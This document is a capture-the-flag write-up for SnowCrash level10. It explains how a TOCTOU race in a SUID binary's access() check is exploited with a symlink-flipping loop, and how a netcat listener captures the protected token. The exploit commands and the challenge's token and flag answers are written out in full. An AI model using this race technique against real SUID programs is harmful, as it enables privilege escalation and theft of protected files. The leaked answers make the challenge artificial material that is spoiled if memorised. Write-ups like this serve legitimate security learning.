# Abstract

```console
level10@SnowCrash:~$ touch /tmp/file
level10@SnowCrash:~$ chmod 777 /tmp/file
level10@SnowCrash:~$ while true; do ln -sf /tmp/file /tmp/link; ln -sf ~/token/link; done
```
```console
level10@SnowCrash:~$ while true; do ~/level10 /tmp/link 127.0.0.1; done
```
```console
level10@SnowCrash:~$ nc -lk 6969
[...]
woupa2yuojeeaaed06riuj63c
[...]
level10@SnowCrash:~$ su flag10
Password:
flag10@SnowCrash:~$ getflag
feulo4b72j7edeahuete3no7c
```

***

# Steps

## Initial indications

```console
level10@SnowCrash:~$ ll
total 16
-rwsr-sr-x+ 1 flag10 level10 10817 Mar  5  2016 level10
-rw-------  1 flag10 flag10     26 Mar  5  2016 token
```

```console
level10@SnowCrash:~$ find / -user flag10 -print 2>/dev/null
level10@SnowCrash:~$
```

As already seen in previous chapters we have an executable `level10` with the suid bit and owner _flag10_.
'token' is a file that belongs to user _flag10_ but has very limited permissions (read/write).

Let us now try to run the executable and see if we get additional hints:

```console
level10@SnowCrash:~$ ltrace ./level10
__libc_start_main(0x80486d4, 1, 0xbffff7b4, 0x8048970, 0x80489e0 <unfinished ...>
printf("%s file host\n\tsends file to ho"..., "./level10"./level10 file host
	sends file to host if you have access to it
)                     = 65
exit(1 <unfinished ...>
+++ exited (status 1) +++
```
The executable needs more arguments passed by us (`file`, `host`).

## Binary file analysis

Let's try out `token` and `localhost` as arguments:

```console
level10@SnowCrash:~$ ltrace ./level10 token 127.0.0.1
__libc_start_main(0x80486d4, 3, 0xbffff7a4, 0x8048970, 0x80489e0 <unfinished ...>
access("token", 4)                                                             = -1
printf("You don't have access to %s\n", "token"You don't have access to token
)                               = 31
+++ exited (status 31) +++
```

We can see that `access` is checking for the **mode 4**, which is equivalent to `R_OK`(reading permissions). [[1]](https://man7.org/linux/man-pages/man2/access.2.html) We have the permissions for read and write as user _flag10_, but unfortunately `access` is performing the checks on the real UID (which in our case refers to _level10_) and not the effective UID (which due to the SUID bit on the executable `level10` refers to _flag10_). [[1]](https://man7.org/linux/man-pages/man2/access.2.html), [[2]](https://stackoverflow.com/questions/32455684/difference-between-real-user-id-effective-user-id-and-saved-user-id)

Let's create a file where we have read permissions with the real user calling the process, which is user _level10_ in our case.

```shell
echo banana > /tmp/file
```

and rerun the binary with it. 

```console
level10@SnowCrash:~$ ltrace ./level10 /tmp/file 127.0.0.1
__libc_start_main(0x80486d4, 3, 0xbffff774, 0x8048970, 0x80489e0 <unfinished ...>
access("/tmp/file", 4)                                                                  = 0
printf("Connecting to %s:6969 .. ", "127.0.0.1")                                   = 37
fflush(0xb7fd1a20Connecting to 127.0.0.1:6969 .. )                                                                      = 0
socket(2, 1, 0)                                                                         = 3
inet_addr("127.0.0.1")                                                             = 0x15b2a8c0
htons(6969, 1, 0, 0, 0)                                                                 = 14619
connect(3, 0xbffff6bc, 16, 0, 0)                                                        = -1
printf("Unable to connect to host %s\n", "127.0.0.1"Unable to connect to host 127.0.0.1
)                              = 41
exit(1 <unfinished ...>
+++ exited (status 1) +++
```
As we can't connect to the host, we need to run something to actually connect to on `port 6969` as the `fflush` call shows us. Let's open a new TTY and run [netcat in listen mode on 6969](https://github.com/hennneh/snow-crash/wiki/Commands-and-Tools#netcat-port-listening) there and rerun the binary. 

```console
on TTY2 --->
level10@SnowCrash:~$ nc -l 6969
.*( )*.
banana

on TTY1 -->
level10@SnowCrash:~$ ./level10 /tmp/file 127.0.0.1
Connecting to 127.0.0.1:6969 .. Connected!
Sending file .. wrote file!
```

Great, we receive the contents of the `file`! Now we only need to be able to access `token`. Using `man access` we learn about a race condition vulnerability called **time-of-check to time-of-use** as well as the fact that symbolic links are always being dereferenced. [[3]](https://en.wikipedia.org/wiki/Time-of-check_to_time-of-use)] 

## "Time-of-check to time-of-use" exploit

Let's create a script that moves a symbolic link between `file` and `token`. [[4]](https://security.stackexchange.com/questions/42659/how-is-using-acces-opening-a-security-hole)
The flag `-f` is used to change an existing symbolic link to another destination. [[5]](https://unix.stackexchange.com/questions/151999/how-to-change-where-a-symlink-points) 

```shell
while true; do
ln -sf /tmp/file /tmp/link
ln -sf ~/token /tmp/link
done
```

Let's run this script in our first TTY and create a second script to launch the `level10` binary in a loop on our second TTY. 

```shell
while true; do
~/level10 /tmp/link 127.0.0.1
done
```

Now we need to open a third TTY, where we run `nc` and [keep listening after a successful connection](https://github.com/hennneh/snow-crash/wiki/Commands-and-Tools#netcat-port-listening). 

```console
level10@SnowCrash:~$ nc -lk 6969
[...]
.*( )*.
banana
.*( )*.
banana
.*( )*.
woupa2yuojeeaaed06riuj63c
[...]
```

There is our password for _flag10_ where we can run `getflag`!

***

# Sources

[1] https://man7.org/linux/man-pages/man2/access.2.html

[2] https://stackoverflow.com/questions/32455684/difference-between-real-user-id-effective-user-id-and-saved-user-id

[3] https://en.wikipedia.org/wiki/Time-of-check_to_time-of-use

[4] https://security.stackexchange.com/questions/42659/how-is-using-acces-opening-a-security-hole

[5] https://unix.stackexchange.com/questions/151999/how-to-change-where-a-symlink-points

***

# Appendix